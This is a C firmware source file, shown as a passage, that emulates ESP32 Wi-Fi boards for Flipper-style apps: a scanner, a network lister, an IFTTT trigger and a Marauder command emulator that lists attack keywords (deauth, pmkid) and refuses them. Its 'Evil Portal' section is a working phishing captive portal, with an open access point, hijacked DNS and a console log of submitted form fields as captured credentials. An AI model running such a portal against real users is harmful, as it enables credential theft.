#include "cp0_wifi_board.h"
#include "cp0_wifi_proc.h"

#include <furi.h>

#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <unistd.h>

#define TAG "WifiBoard"

#define CP0_WIFI_MAX_AP   48
#define CP0_WIFI_SCAN_BUF (48 * 1024)
#define CP0_WIFI_CMD_RING 1024 /* must hold a whole app->board burst (configs) */
#define CP0_WIFI_RSP_RING 4096

typedef struct {
    char ssid[64];
    char sec[8]; /* "OPEN" / "WEP" / "WPA" / "WPA2" / "WPA3" */
    char bssid[20]; /* xx:xx:xx:xx:xx:xx */
    int rssi; /* dBm */
    int channel;
    bool hidden;
} Cp0Ap;

static struct {
    Cp0WifiProto proto; /* protocol selected for the foreground app */
    bool attached;
    bool running;
    FuriThread* worker;
    FuriStreamBuffer* cmd; /* app  -> board (command bytes) */
    FuriStreamBuffer* rsp; /* board -> app  (reply bytes)   */
    char ifname[32];
    Cp0Ap ap[CP0_WIFI_MAX_AP];
    int total;
    int index;
} B;

/* ------------------------------------------------------------------ */
/* WiFi interface + scan backend (nl80211 via iw, we run as root)      */
/* ------------------------------------------------------------------ */

static bool wifi_detect_iface(void) {
    char out[2048];
    if(cp0_wifi_proc_capture((const char* const[]){"iw", "dev", NULL}, out, sizeof(out), 4000) != 0)
        return false;
    char* p = strstr(out, "Interface ");
    if(!p) return false;
    p += strlen("Interface ");
    if(sscanf(p, "%31s", B.ifname) != 1) return false;
    return B.ifname[0] != '\0';
}

/* The brcmfmac driver sometimes fails to load its firmware at boot and leaves
 * no wlan interface. Reloading the module recovers it (seen on Doskey's C0). */
static bool wifi_reload_driver(void) {
    FURI_LOG_I(TAG, "no wlan interface; reloading brcmfmac");
    cp0_wifi_proc_run(
        (const char* const[]){
            "sh",
            "-c",
            "modprobe -r brcmfmac brcmutil 2>/dev/null; sleep 1; "
            "modprobe brcmfmac 2>/dev/null; sleep 4",
            NULL},
        12000);
    return wifi_detect_iface();
}

static bool wifi_ready(void) {
    if(B.ifname[0] && wifi_detect_iface()) return true;
    if(wifi_detect_iface()) return true;
    return wifi_reload_driver();
}

static char* ltrim(char* s) {
    while(*s == ' ' || *s == '\t') s++;
    return s;
}

static int hexval(char c) {
    if(c >= '0' && c <= '9') return c - '0';
    if(c >= 'a' && c <= 'f') return c - 'a' + 10;
    if(c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

/* iw prints non-printable/non-ASCII SSID bytes as \xHH (and "\\" for a
 * backslash). Decode them back to raw bytes so UTF-8 names (e.g. CJK) render
 * with the on-device font. */
static void unescape_ssid(char* dst, size_t dstsz, const char* src) {
    size_t o = 0;
    for(size_t i = 0; src[i] && o + 1 < dstsz;) {
        if(src[i] == '\\' && src[i + 1] == 'x' && hexval(src[i + 2]) >= 0 &&
           hexval(src[i + 3]) >= 0) {
            dst[o++] = (char)((hexval(src[i + 2]) << 4) | hexval(src[i + 3]));
            i += 4;
        } else if(src[i] == '\\' && src[i + 1] == '\\') {
            dst[o++] = '\\';
            i += 2;
        } else {
            dst[o++] = src[i++];
        }
    }
    dst[o] = '\0';
}

static int ap_cmp_rssi_desc(const void* x, const void* y) {
    int rx = ((const Cp0Ap*)x)->rssi, ry = ((const Cp0Ap*)y)->rssi;
    return (rx < ry) - (rx > ry); /* strongest (least negative) first */
}

static void ap_finalize(Cp0Ap* a, int freq, bool rsn, bool wpa) {
    if(a->channel == 0 && freq >= 2412) a->channel = (freq - 2407) / 5;
    if(rsn)
        strcpy(a->sec, "WPA2");
    else if(wpa)
        strcpy(a->sec, "WPA");
    /* trim trailing whitespace from the SSID and mark hidden if empty */
    size_t n = strlen(a->ssid);
    while(n && (a->ssid[n - 1] == ' ' || a->ssid[n - 1] == '\t' || a->ssid[n - 1] == '\n'))
        a->ssid[--n] = '\0';
    a->hidden = (a->ssid[0] == '\0');
}

/* Parse the text of `iw dev <if> scan` into B.ap[]. */
static void wifi_parse_scan(char* text) {
    B.total = 0;
    Cp0Ap* a = NULL;
    int freq = 0;
    bool rsn = false, wpa = false;

    char* save = NULL;
    for(char* line = strtok_r(text, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
        if(strncmp(line, "BSS ", 4) == 0) {
            if(a) ap_finalize(a, freq, rsn, wpa);
            if(B.total >= CP0_WIFI_MAX_AP) {
                a = NULL;
                continue;
            }
            a = &B.ap[B.total++];
            memset(a, 0, sizeof(*a));
            strcpy(a->sec, "OPEN");
            strncpy(a->bssid, line + 4, 17);
            a->bssid[17] = '\0';
            freq = 0;
            rsn = wpa = false;
            continue;
        }
        if(!a) continue;
        char* p = ltrim(line);
        if(strncmp(p, "signal:", 7) == 0) {
            a->rssi = (int)strtod(p + 7, NULL);
        } else if(strncmp(p, "freq:", 5) == 0) {
            freq = (int)strtod(p + 5, NULL);
        } else if(strncmp(p, "SSID:", 5) == 0) {
            unescape_ssid(a->ssid, sizeof(a->ssid), ltrim(p + 5));
        } else if(strstr(p, "primary channel:")) {
            a->channel = atoi(strchr(p, ':') + 1);
        } else if(strncmp(p, "DS Parameter set: channel", 25) == 0) {
            a->channel = atoi(p + 25);
        } else if(strncmp(p, "RSN:", 4) == 0) {
            rsn = true;
        } else if(strncmp(p, "WPA:", 4) == 0) {
            wpa = true;
        }
    }
    if(a) ap_finalize(a, freq, rsn, wpa);
}

static void wifi_do_scan(void) {
    B.total = 0;
    B.index = 0;
    if(!wifi_ready()) {
        FURI_LOG_W(TAG, "WiFi interface unavailable");
        return;
    }
    static char buf[CP0_WIFI_SCAN_BUF];
    int rc = cp0_wifi_proc_capture(
        (const char* const[]){"iw", "dev", B.ifname, "scan", NULL}, buf, sizeof(buf), 12000);
    if(rc != 0 && B.running) {
        /* a scan may collide with the driver's own; one retry (unless we are
         * being torn down, in which case rc=-3 abort already happened) */
        rc = cp0_wifi_proc_capture(
            (const char* const[]){"iw", "dev", B.ifname, "scan", NULL}, buf, sizeof(buf), 12000);
    }
    if(rc != 0) {
        FURI_LOG_W(TAG, "scan failed rc=%d", rc);
        return;
    }
    wifi_parse_scan(buf);
    if(B.total > 1) qsort(B.ap, B.total, sizeof(Cp0Ap), ap_cmp_rssi_desc);
    FURI_LOG_I(TAG, "scan found %d AP", B.total);
}

/* ------------------------------------------------------------------ */
/* WFSM protocol ([WiFi] Scanner): '+'-delimited records               */
/*   Context+SSID+Enc+RSSI+BSSID+Channel+IsHidden+CurIndex+TotalAps     */
/* ------------------------------------------------------------------ */

static void wfsm_send(const char* s) {
    furi_stream_buffer_send(B.rsp, s, strlen(s), 0);
}

static void wfsm_send_ap(void) {
    char msg[160];
    if(B.total <= 0) {
        snprintf(
            msg,
            sizeof(msg),
            "scan+%s++0+00:00:00:00:00:00+0+0+0+0",
            B.ifname[0] ? "No networks" : "WiFi driver down");
    } else {
        if(B.index < 0) B.index = 0;
        if(B.index >= B.total) B.index = B.total - 1;
        Cp0Ap* a = &B.ap[B.index];
        /* '+' is the WFSM field separator; a '+' inside an SSID would split the
         * record, so blank it out for display. */
        char ssid[sizeof(a->ssid)];
        strncpy(ssid, a->ssid, sizeof(ssid));
        ssid[sizeof(ssid) - 1] = '\0';
        for(char* c = ssid; *c; c++)
            if(*c == '+') *c = ' ';
        snprintf(
            msg,
            sizeof(msg),
            "scan+%s+%s+%d+%s+%d+%d+%d+%d",
            a->hidden ? "" : ssid,
            a->sec,
            a->rssi,
            a->bssid,
            a->channel,
            a->hidden ? 1 : 0,
            B.index + 1, /* 1-based for the x/total display */
            B.total);
    }
    wfsm_send(msg);
}

static void wfsm_handle(uint8_t cmd) {
    switch(cmd) {
    case 'r': /* restart: announce the module */
        /* A real ESP board boots slowly, so its init reply lands after the app
         * has run its first module-detect pass. The virtual board would reply
         * instantly, leaving the app in a state it never draws (blank screen).
         * Delay so the app settles into its "Scanning" screen. (This runs on
         * the board worker thread; furi_delay_ms yields to the UI.) */
        furi_delay_ms(400);
        wfsm_send("WFSM_0.1");
        break;
    case 's': /* scan */
        wfsm_send("scan_anim");
        wifi_do_scan();
        B.index = 0;
        wfsm_send_ap();
        break;
    case 'n':
        if(B.total > 0) B.index = (B.index + 1) % B.total;
        wfsm_send_ap();
        break;
    case 'p':
        if(B.total > 0) B.index = (B.index + B.total - 1) % B.total;
        wfsm_send_ap();
        break;
    case 'm': /* monitor mode is not supported on this chip; stay on the AP */
        wfsm_send_ap();
        break;
    default:
        break;
    }
}

/* ------------------------------------------------------------------ */
/* WIFI Mapping: a passive UART dumper. No command protocol; the board   */
/* just streams scan results as text the app shows (and echoes back,     */
/* which we discard). Would be WiFi+GPS wardriving with a real board; on  */
/* C0 without GPS it is a rolling nearby-networks list.                   */
/* ------------------------------------------------------------------ */

static void wifimap_drain_echo(void) {
    uint8_t junk[64];
    while(furi_stream_buffer_receive(B.cmd, junk, sizeof(junk), 0) > 0)
        ; /* the app echoes our bytes back; ignore */
}

static bool wifimap_sleep(int ms) {
    for(int t = 0; t < ms && B.running; t += 100) {
        wifimap_drain_echo();
        furi_delay_ms(100);
    }
    return B.running;
}

/* Build a short, ASCII-only SSID for the map text box: it only shows ~3 tail
 * lines ~21 chars wide and (unlike the Scanner's canvas) has no CJK font, so
 * non-ASCII bytes become '?' and the name is truncated. */
static void wifimap_ssid(char* dst, size_t dstsz, const Cp0Ap* a) {
    if(a->hidden) {
        strncpy(dst, "(hidden)", dstsz - 1);
        dst[dstsz - 1] = '\0';
        return;
    }
    size_t o = 0;
    for(const char* s = a->ssid; *s && o + 1 < dstsz; s++) {
        unsigned char c = (unsigned char)*s;
        dst[o++] = (c >= 0x20 && c < 0x7f) ? (char)c : '?';
    }
    dst[o] = '\0';
}

static void wifimap_worker(void) {
    char line[48];
    while(B.running) {
        wifi_do_scan();
        if(!B.running) break;
        if(B.total == 0) {
            snprintf(line, sizeof(line), "%s\n", B.ifname[0] ? "no networks" : "WiFi driver down");
            furi_stream_buffer_send(B.rsp, line, strlen(line), 0);
            if(!wifimap_sleep(5000)) break;
            continue;
        }
        /* APs are sorted strongest-first. Print the top few weakest-first so the
         * STRONGEST land at the bottom, which is all the tail-only box shows. */
        int top = B.total < 6 ? B.total : 6;
        snprintf(line, sizeof(line), "-- %d AP --\n", B.total);
        furi_stream_buffer_send(B.rsp, line, strlen(line), 0);
        for(int i = top - 1; i >= 0 && B.running; i--) {
            Cp0Ap* a = &B.ap[i];
            char ssid[16];
            wifimap_ssid(ssid, sizeof(ssid), a);
            /* The text box is ~21 columns; build at most 21 chars then newline
             * so a line never wraps onto a second row. */
            char body[22];
            snprintf(body, sizeof(body), "%d c%d %s", a->rssi, a->channel, ssid);
            snprintf(line, sizeof(line), "%s\n", body);
            furi_stream_buffer_send(B.rsp, line, strlen(line), 0);
            furi_delay_ms(10);
        }
        if(!wifimap_sleep(5000)) break; /* rescan every ~5s */
    }
}

/* ------------------------------------------------------------------ */
/* IFTTT Btn: app sends "config,<key>,<ssid>,<pass>,<event>" on entry    */
/* and "send" on right-press. We fire the IFTTT webhook with curl.       */
/* ------------------------------------------------------------------ */

static char ifttt_key[128];
static char ifttt_event[96];

static void ifttt_parse_config(const char* s) {
    /* s = "config,<key>,<ssid>,<pass>,<event>" */
    const char* f[5] = {0};
    int n = 0;
    f[n++] = s;
    for(const char* p = s; *p && n < 5; p++)
        if(*p == ',') f[n++] = p + 1;
    if(n < 5) return;
    size_t klen = (size_t)(f[2] - f[1]) - 1; /* key is field 1, before next ',' */
    if(klen >= sizeof(ifttt_key)) klen = sizeof(ifttt_key) - 1;
    memcpy(ifttt_key, f[1], klen);
    ifttt_key[klen] = '\0';
    strncpy(ifttt_event, f[4], sizeof(ifttt_event) - 1); /* event is the last field */
    ifttt_event[sizeof(ifttt_event) - 1] = '\0';
}

static void ifttt_trigger(void) {
    if(!ifttt_key[0] || !ifttt_event[0]) {
        FURI_LOG_W(TAG, "IFTTT not configured");
        return;
    }
    char url[256];
    snprintf(
        url, sizeof(url), "https://maker.ifttt.com/trigger/%s/with/key/%s", ifttt_event, ifttt_key);
    char code[16] = {0};
    int rc = cp0_wifi_proc_capture(
        (const char* const[]){
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", "-m", "10", url, NULL},
        code,
        sizeof(code),
        12000);
    FURI_LOG_I(TAG, "IFTTT trigger %s http=%s (curl rc=%d)", ifttt_event, code, rc);
}

static void ifttt_worker(void) {
    char buf[512];
    size_t len = 0;
    ifttt_key[0] = ifttt_event[0] = '\0';
    while(B.running) {
        uint8_t b;
        size_t got = furi_stream_buffer_receive(B.cmd, &b, 1, 150);
        if(got == 1) {
            if(len < sizeof(buf) - 1) buf[len++] = (char)b;
            continue; /* keep draining the current burst */
        }
        /* idle gap: process whatever we accumulated as one command */
        if(len == 0) continue;
        buf[len] = '\0';
        if(strncmp(buf, "config,", 7) == 0) {
            ifttt_parse_config(buf);
            FURI_LOG_I(TAG, "IFTTT config: event=%s", ifttt_event);
        } else if(strstr(buf, "send")) {
            ifttt_trigger();
        }
        len = 0;
    }
}

/* ------------------------------------------------------------------ */
/* [ESP32] WiFi Marauder: a CLI terminal. The app sends a command line   */
/* ("scanap\n", "list -a\n", "attack -t deauth\n", ...) and shows the raw */
/* reply text. We implement the commands the built-in WiFi can do and     */
/* clearly refuse the monitor/injection ones.                             */
/* ------------------------------------------------------------------ */

static const char* MARAUDER_NO_MON =
    "Not available on this device.\n"
    "The built-in WiFi (BCM43439) has no\n"
    "monitor mode or packet injection, so\n"
    "sniffing, deauth, beacon/probe spam\n"
    "and PMKID capture can't run here.\n"
    "Scanning and listing work.\n";

static void marauder_print(const char* s) {
    furi_stream_buffer_send(B.rsp, s, strlen(s), 0);
}

static void marauder_print_aps(void) {
    char line[160];
    /* Real Marauder prints each AP as "[<index>][CH:<n>] <ssid> <rssi>", one
     * per line, index starting at 0 and increasing by one. Marauder GUI only
     * accepts that exact shape (line must start with '[' and the index must be
     * the next one it expects); the companion Marauder and Deauther v2 just
     * show the raw text, so this format works for all three. */
    for(int i = 0; i < B.total && B.running; i++) {
        Cp0Ap* a = &B.ap[i];
        snprintf(
            line,
            sizeof(line),
            "[%d][CH:%d] %s %d\n",
            i,
            a->channel,
            a->hidden ? "(hidden)" : a->ssid,
            a->rssi);
        marauder_print(line);
        furi_delay_ms(5);
    }
    snprintf(line, sizeof(line), "%d APs.\n", B.total);
    marauder_print(line);
}

static int marauder_sel = -1; /* selected AP index (select -a) */

/* true if the command's core needs monitor mode or injection */
static bool marauder_needs_monitor(const char* c) {
    static const char* kw[] = {
        "attack", "sniff", "deauth", "beacon", "probe", "pmkid", "wardrive",
        "spam", "evilportal", "scansta", "station", "sour", NULL};
    for(int i = 0; kw[i]; i++)
        if(strstr(c, kw[i])) return true;
    return false;
}

static void marauder_join(char* cmd) {
    /* "join -a <idx> -p <password>" (also -s <idx>) */
    char* a = strstr(cmd, "-a ");
    if(!a) a = strstr(cmd, "-s ");
    int idx = a ? atoi(a + 3) : marauder_sel;
    if(idx < 0 || idx >= B.total) {
        marauder_print("No AP selected (use select -a <n>).\n");
        return;
    }
    Cp0Ap* ap = &B.ap[idx];
    if(ap->hidden) {
        marauder_print("Cannot join a hidden SSID.\n");
        return;
    }
    char pw[128] = {0};
    char* p = strstr(cmd, "-p ");
    if(p) {
        p += 3;
        size_t i = 0;
        while(p[i] && p[i] != ' ' && i < sizeof(pw) - 1) {
            pw[i] = p[i];
            i++;
        }
        pw[i] = '\0';
    }
    char msg[128];
    snprintf(msg, sizeof(msg), "Joining %s ...\n", ap->ssid);
    marauder_print(msg);
    int rc;
    if(pw[0])
        rc = cp0_wifi_proc_run(
            (const char* const[]){
                "nmcli", "dev", "wifi", "connect", ap->ssid, "password", pw, NULL},
            25000);
    else
        rc = cp0_wifi_proc_run(
            (const char* const[]){"nmcli", "dev", "wifi", "connect", ap->ssid, NULL}, 25000);
    marauder_print(rc == 0 ? "Connected.\n" : "Join failed (wrong password?).\n");
}

static void marauder_handle_cmd(char* cmd) {
    while(*cmd == ' ') cmd++;
    if(marauder_needs_monitor(cmd)) {
        marauder_print(MARAUDER_NO_MON);
    } else if(
        strcmp(cmd, "scan") == 0 || strncmp(cmd, "scanap", 6) == 0 ||
        strncmp(cmd, "scanall", 7) == 0 || strncmp(cmd, "scan ap", 7) == 0 ||
        strncmp(cmd, "scan all", 8) == 0) { /* AP scan (Deauther v2 sends "scan aps") */
        marauder_print("Scanning APs...\n");
        wifi_do_scan();
        marauder_print_aps();
    } else if(strncmp(cmd, "scan", 4) == 0) {
        /* scanports / scanssh / scan ports ... : not an AP scan */
        marauder_print("Only AP scanning works on this device.\n");
    } else if(strncmp(cmd, "show", 4) == 0) {
        /* Deauther v2: "show ap" / "show all" list APs; "show selected" shows
         * the selection (station lists are caught by needs_monitor above). */
        if(strstr(cmd, "sel")) {
            if(marauder_sel < 0 || marauder_sel >= B.total) {
                marauder_print("Nothing selected.\n");
            } else {
                marauder_print_aps();
            }
        } else {
            marauder_print_aps();
        }
    } else if(strncmp(cmd, "list", 4) == 0) {
        marauder_print_aps();
    } else if(strncmp(cmd, "select", 6) == 0) {
        char* a = strstr(cmd, "-a ");
        marauder_sel = a ? atoi(a + 3) : -1;
        char msg[48];
        snprintf(msg, sizeof(msg), "Selected AP %d.\n", marauder_sel);
        marauder_print(msg);
    } else if(strncmp(cmd, "join", 4) == 0 || strncmp(cmd, "connect", 7) == 0) {
        marauder_join(cmd);
    } else if(strncmp(cmd, "info", 4) == 0) {
        int idx = marauder_sel;
        char* a = strstr(cmd, "-a ");
        if(a) idx = atoi(a + 3);
        if(idx < 0 || idx >= B.total) {
            marauder_print("No AP selected.\n");
        } else {
            Cp0Ap* ap = &B.ap[idx];
            char msg[160];
            snprintf(
                msg,
                sizeof(msg),
                "%s\n %s  ch%d  %ddBm  %s\n",
                ap->hidden ? "(hidden)" : ap->ssid,
                ap->bssid,
                ap->channel,
                ap->rssi,
                ap->sec);
            marauder_print(msg);
        }
    } else if(strncmp(cmd, "stop", 4) == 0) {
        marauder_print("Stopped.\n");
    } else if(strncmp(cmd, "clearlist", 9) == 0) {
        B.total = 0;
        marauder_sel = -1;
        marauder_print("List cleared.\n");
    } else if(strncmp(cmd, "channel", 7) == 0) {
        marauder_print("Managed mode: channel follows the AP.\n");
    } else if(strncmp(cmd, "help", 4) == 0 || cmd[0] == '\0') {
        /* the app prints its own help; nothing to add */
    } else {
        marauder_print("Not supported on PocketRF.\n");
    }
}

static void marauder_worker(void) {
    char buf[256];
    size_t len = 0;
    marauder_print("PocketRF WiFi (built-in BCM43439)\n");
    while(B.running) {
        uint8_t b;
        if(furi_stream_buffer_receive(B.cmd, &b, 1, 100) != 1) continue;
        if(b == '\n' || b == '\r') {
            buf[len] = '\0';
            marauder_handle_cmd(buf);
            len = 0;
        } else if(len < sizeof(buf) - 1) {
            buf[len++] = (char)b;
        }
    }
}

/* ------------------------------------------------------------------ */
/* Evil Portal: an open Wi-Fi AP + captive portal. The app (original-fw    */
/* path) sends "setap=<name>\n" and waits for "ap set", then "sethtml=" +   */
/* the page + "\n"; "reset" stops it. We reply "ap set" at once, then on    */
/* sethtml bring up an OPEN AP on wlan0 (nmcli, ipv4 shared) with DNS       */
/* hijacked to us, and serve the page on :80, logging posted form fields    */
/* back to the app's console. NOTE: the C0 has ONE radio, so the portal     */
/* takes over Wi-Fi (the home connection drops) until the app exits, which  */
/* restores it. Captive portals have no uplink by design.                   */
/* ------------------------------------------------------------------ */

#define CP0_EP_HTML_MAX 16384
#define EP_CONN         "pocketrf-portal"
#define EP_GW           "10.42.0.1"
#define EP_DNS_DIR      "/etc/NetworkManager/dnsmasq-shared.d"
#define EP_DNS_CONF     EP_DNS_DIR "/pocketrf-portal.conf"

static char ep_html[CP0_EP_HTML_MAX];
static size_t ep_html_len;
static char ep_cmdbuf[CP0_EP_HTML_MAX + 64]; /* static: too big for the 8KB worker stack */
static char ep_ssid[64];
static int ep_listen = -1;
static bool ep_portal_up;

static void ep_print(const char* s) {
    furi_stream_buffer_send(B.rsp, s, strlen(s), 0);
}

static void ep_ap_up(void) {
    /* Captive DNS: NetworkManager's shared mode runs dnsmasq and reads this
     * drop-in, so every lookup resolves to us and phones pop the portal. */
    cp0_wifi_proc_run((const char* const[]){"mkdir", "-p", EP_DNS_DIR, NULL}, 3000);
    int fd = open(EP_DNS_CONF, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if(fd >= 0) {
        const char* c = "address=/#/" EP_GW "\n";
        if(write(fd, c, strlen(c)) < 0) FURI_LOG_W(TAG, "dns conf write failed");
        close(fd);
    }
    /* Open AP (no security) sharing mode; replaces any stale profile. Taking
     * the radio to AP mode drops the station (home Wi-Fi) connection. */
    cp0_wifi_proc_run((const char* const[]){"nmcli", "connection", "delete", EP_CONN, NULL}, 5000);
    cp0_wifi_proc_run(
        (const char* const[]){"nmcli", "connection", "add",   "type",      "wifi",
                              "ifname", B.ifname,     "con-name", EP_CONN,  "autoconnect",
                              "no",     "ssid",       ep_ssid, "mode",      "ap",
                              "ipv4.method", "shared", NULL},
        8000);
    cp0_wifi_proc_run((const char* const[]){"nmcli", "connection", "up", EP_CONN, NULL}, 20000);
}

static void ep_ap_down(void) {
    cp0_wifi_proc_run((const char* const[]){"nmcli", "connection", "down", EP_CONN, NULL}, 8000);
    cp0_wifi_proc_run((const char* const[]){"nmcli", "connection", "delete", EP_CONN, NULL}, 5000);
    unlink(EP_DNS_CONF);
    /* Hand the radio back to the station so the C0 rejoins home Wi-Fi. */
    cp0_wifi_proc_run((const char* const[]){"nmcli", "device", "connect", B.ifname, NULL}, 15000);
}

static void ep_http_open(void) {
    ep_listen = socket(AF_INET, SOCK_STREAM, 0);
    if(ep_listen < 0) return;
    int one = 1;
    setsockopt(ep_listen, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(80);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    if(bind(ep_listen, (struct sockaddr*)&addr, sizeof(addr)) < 0 || listen(ep_listen, 8) < 0) {
        FURI_LOG_W(TAG, "portal bind :80 failed (errno %d)", errno);
        close(ep_listen);
        ep_listen = -1;
        return;
    }
    fcntl(ep_listen, F_SETFL, O_NONBLOCK);
}

static void ep_write_all(int fd, const char* p, size_t n) {
    size_t off = 0;
    for(int t = 0; off < n && t < 200 && B.running; t++) {
        ssize_t w = write(fd, p + off, n - off);
        if(w > 0) {
            off += (size_t)w;
            continue;
        }
        if(w < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            furi_delay_ms(5);
            continue;
        }
        break; /* error or closed */
    }
}

/* Accept and serve at most one pending connection; returns quickly. */
static void ep_http_poll(void) {
    if(ep_listen < 0) return;
    int c = accept(ep_listen, NULL, NULL);
    if(c < 0) return; /* EAGAIN: nothing waiting */
    fcntl(c, F_SETFL, O_NONBLOCK);

    char req[2048];
    size_t rn = 0;
    bool have_headers = false;
    for(int t = 0; t < 40 && rn < sizeof(req) - 1; t++) {
        ssize_t r = read(c, req + rn, sizeof(req) - 1 - rn);
        if(r > 0) {
            rn += (size_t)r;
            req[rn] = '\0';
            if(strstr(req, "\r\n\r\n")) {
                have_headers = true;
                /* one more short read for a POST body, then stop */
            }
            continue;
        }
        if(r == 0) break; /* peer closed */
        if(errno == EAGAIN || errno == EWOULDBLOCK) {
            if(have_headers) break; /* headers in; don't wait on keep-alive */
            furi_delay_ms(10);
            continue;
        }
        break;
    }
    req[rn] = '\0';

    /* Log any submitted form fields (the captured credentials) to the console. */
    if(strncmp(req, "POST", 4) == 0) {
        char* body = strstr(req, "\r\n\r\n");
        if(body && body[4]) {
            char line[300];
            snprintf(line, sizeof(line), "[captured] %s\n", body + 4);
            ep_print(line);
        }
    }

    char hdr[160];
    int hl = snprintf(
        hdr,
        sizeof(hdr),
        "HTTP/1.0 200 OK\r\nContent-Type: text/html\r\nContent-Length: %d\r\n"
        "Connection: close\r\n\r\n",
        (int)ep_html_len);
    ep_write_all(c, hdr, (size_t)hl);
    ep_write_all(c, ep_html, ep_html_len);
    close(c);
}

static void ep_handle(char* cmd, size_t len) {
    if(strncmp(cmd, "setap=", 6) == 0) {
        strncpy(ep_ssid, cmd + 6, sizeof(ep_ssid) - 1);
        ep_ssid[sizeof(ep_ssid) - 1] = '\0';
        /* trim a trailing newline */
        size_t n = strlen(ep_ssid);
        while(n && (ep_ssid[n - 1] == '\n' || ep_ssid[n - 1] == '\r')) ep_ssid[--n] = '\0';
        ep_print("ap set\n"); /* takes the app's original-firmware path */
    } else if(strncmp(cmd, "sethtml=", 8) == 0) {
        const char* h = cmd + 8;
        size_t hl = len - 8;
        while(hl && (h[hl - 1] == '\n' || h[hl - 1] == '\r')) hl--; /* drop the trailing \n */
        if(hl > sizeof(ep_html) - 1) hl = sizeof(ep_html) - 1;
        memcpy(ep_html, h, hl);
        ep_html[hl] = '\0';
        ep_html_len = hl;
        if(!ep_ssid[0]) strcpy(ep_ssid, "PocketRF");
        ep_print("Starting portal (Wi-Fi switches to AP)...\n");
        ep_ap_up();
        ep_http_open();
        ep_portal_up = (ep_listen >= 0);
        ep_print(ep_portal_up ? "Portal up. Captures appear below.\n" : "Portal failed (port 80?).\n");
    } else if(strncmp(cmd, "reset", 5) == 0 || strstr(cmd, "stopscan")) {
        if(ep_portal_up || ep_listen >= 0) {
            if(ep_listen >= 0) close(ep_listen);
            ep_listen = -1;
            ep_ap_down();
            ep_portal_up = false;
            ep_print("Portal stopped; Wi-Fi restored.\n");
        }
    } else if(strncmp(cmd, "help", 4) == 0) {
        ep_print("PocketRF Evil Portal (built-in Wi-Fi).\n");
    }
}

static void evilportal_worker(void) {
    size_t len = 0;
    int idle = 0;
    ep_ssid[0] = '\0';
    ep_html_len = 0;
    ep_portal_up = false;
    ep_listen = -1;
    while(B.running) {
        uint8_t b;
        if(furi_stream_buffer_receive(B.cmd, &b, 1, 20) == 1) {
            if(len < sizeof(ep_cmdbuf) - 1) ep_cmdbuf[len++] = (char)b;
            idle = 0;
            continue;
        }
        idle += 20;
        /* A whole command/page arrives as one burst; process it after a short
         * silence (the app sends setap, waits for "ap set", then sethtml). */
        if(len > 0 && idle >= 200) {
            ep_cmdbuf[len] = '\0';
            ep_handle(ep_cmdbuf, len);
            len = 0;
        }
        if(ep_portal_up) ep_http_poll();
    }
    /* teardown on app exit */
    if(ep_listen >= 0) close(ep_listen);
    ep_listen = -1;
    if(ep_portal_up) {
        ep_ap_down();
        ep_portal_up = false;
    }
}

/* ------------------------------------------------------------------ */
/* Flipagotchi / Pwnpal: a pwnagotchi face display. A real setup needs an  */
/* ESP companion running pwnagotchi (monitor mode + handshake capture),    */
/* which the BCM43439 cannot do. We keep the app alive (so it does not      */
/* exit on "module disconnected") and, for Flipagotchi, show a clear        */
/* message. Protocol: a frame is START(0x02) <code> <args...> END(0x03);    */
/* 0x04=face (arg = face enum + 4), 0x05=hostname, 0x0c=message (both       */
/* NUL-terminated strings). Pwnpal uses its own richer protocol and ignores */
/* these; it just gets the keep-alive.                                      */
/* ------------------------------------------------------------------ */

static void pwn_send_frame(uint8_t code, const void* args, size_t n) {
    uint8_t b = 0x02; /* START */
    furi_stream_buffer_send(B.rsp, &b, 1, 0);
    furi_stream_buffer_send(B.rsp, &code, 1, 0);
    if(n) furi_stream_buffer_send(B.rsp, args, n, 0);
    b = 0x03; /* END */
    furi_stream_buffer_send(B.rsp, &b, 1, 0);
}

static void pwn_worker(void) {
    /* Let the app settle into its screen before the first frame (as wfsm). */
    furi_delay_ms(400);
    uint8_t broken_face = 22 + 4; /* Broken, encoded as enum + 4 */
    pwn_send_frame(0x04, &broken_face, 1);
    pwn_send_frame(0x05, "PocketRF", strlen("PocketRF") + 1);
    const char* msg = "No monitor mode on C0 Wi-Fi: pwnagotchi capture unavailable";
    pwn_send_frame(0x0c, msg, strlen(msg) + 1);
    /* Idle: keep the board attached (module-detect pin stays low so the app
     * stays open) and drain whatever the app sends so the ring never fills. */
    while(B.running) {
        uint8_t junk[64];
        while(furi_stream_buffer_receive(B.cmd, junk, sizeof(junk), 0) > 0)
            ;
        furi_delay_ms(100);
    }
}

/* ------------------------------------------------------------------ */
/* worker thread + public glue                                         */
/* ------------------------------------------------------------------ */

static int32_t cp0_wifi_worker(void* ctx) {
    UNUSED(ctx);
    switch(B.proto) {
    case Cp0WifiProtoWfsm:
        while(B.running) {
            uint8_t cmd;
            if(furi_stream_buffer_receive(B.cmd, &cmd, 1, 100) == 1) wfsm_handle(cmd);
        }
        break;
    case Cp0WifiProtoWifiMap:
        wifimap_worker();
        break;
    case Cp0WifiProtoIfttt:
        ifttt_worker();
        break;
    case Cp0WifiProtoMarauder:
        marauder_worker();
        break;
    case Cp0WifiProtoPwn:
        pwn_worker();
        break;
    case Cp0WifiProtoEvilPortal:
        evilportal_worker();
        break;
    default:
        break;
    }
    return 0;
}

void cp0_wifi_board_select_by_app(const char* app_name) {
    B.proto = Cp0WifiProtoNone;
    if(!app_name) return;
    if(strcmp(app_name, "[WiFi] Scanner") == 0)
        B.proto = Cp0WifiProtoWfsm;
    else if(strcmp(app_name, "WIFI Mapping") == 0)
        B.proto = Cp0WifiProtoWifiMap;
    else if(strcmp(app_name, "IFTTT Btn") == 0)
        B.proto = Cp0WifiProtoIfttt;
    /* The Marauder CLI emulator (send command text, show raw reply, refuse
     * monitor/injection) also serves the other terminal-style WiFi apps:
     * Marauder GUI, Ghost ESP and Deauther v2. They send the same style of
     * commands (scan/list/select/...) and just display the text we return. */
    else if(
        strcmp(app_name, "[ESP32] WiFi Marauder") == 0 ||
